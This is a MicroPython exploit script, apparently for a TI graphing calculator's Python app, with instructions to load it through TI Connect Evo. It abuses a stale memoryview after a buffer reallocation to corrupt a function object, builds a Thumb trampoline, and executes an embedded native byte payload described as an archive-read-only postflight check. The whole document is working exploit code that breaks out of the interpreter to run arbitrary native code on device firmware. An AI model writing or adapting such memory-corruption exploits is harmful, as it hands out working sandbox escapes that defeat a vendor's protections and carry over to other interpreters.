# Archive-read-only GCFIXC postflight.
# Generated from a native Thumb payload. Send the generated .py through
# TI Connect Evo as a Python program, then run it from the Python app.
import gc

def read32(buf, off):
    return (buf[off] | (buf[off + 1] << 8) |
            (buf[off + 2] << 16) | (buf[off + 3] << 24))

def write32(buf, off, value):
    buf[off] = value & 255
    buf[off + 1] = (value >> 8) & 255
    buf[off + 2] = (value >> 16) & 255
    buf[off + 3] = (value >> 24) & 255

a = bytearray(32)
v = memoryview(a)
a.extend(bytearray(1024))
gc.collect()

def entry():
    return 7

base = id(entry)
if read32(v, 0) != id(type(entry)):
    print('LAYOUT MISMATCH')
else:
    # Reserve the remainder of the reclaimed 32-byte block before allocating
    # the payload, so the view cannot overwrite the payload object itself.
    spacer = bytearray(0)
    payload = bytearray(b'\x18\x4b\x10\xb5\xd3\xf8\x04\x25\x17\x4b\x9a\x42\x25\xd1\x4f\xf4\x61\x13\xd3\xf8\x5c\x2a\xa3\xf1\x9f\x43\xa3\xf5\x2a\x13\xa3\xf5\x21\x63\x9a\x42\x19\xd1\x11\x4a\x11\x49\x12\x4c\x12\x48\x12\xf8\x01\x3b\x4b\x40\x82\x42\x04\xfb\x03\xf1\xf8\xd1\x0f\x4a\x93\x42\x0d\xd1\x0f\x4b\x93\xf8\xec\x30\x4b\xb9\x0e\x4b\x93\xf8\x88\x30\xff\x2b\x14\xbf\x5b\x20\x55\x20\x10\xbd\x59\x20\xfc\xe7\x5b\x20\xfa\xe7\x00\xbf\x00\x20\x38\x00\x00\x25\x00\xf0\x84\xdf\xfa\x00\xc5\x9d\x1c\x81\x93\x01\x00\x01\xb0\xf7\xfa\x00\xd5\x13\xde\x90\x00\x08\xfc\x00\x00\xf7\xfa\x00')
    # 32-bit MicroPython 1.13 object layout, OS 7.1.0.4421.
    # ldr r3,[r0,#12]; ldr r3,[r3,#12]; adds r3,#1; bx r3
    v[24] = 0xc3
    v[25] = 0x68
    v[26] = 0xdb
    v[27] = 0x68
    v[28] = 0x01
    v[29] = 0x33
    v[30] = 0x18
    v[31] = 0x47
    write32(v, 12, id(payload))
    write32(v, 16, (base + 24) | 1)
    write32(v, 0, base)
    print('NATIVE', entry())
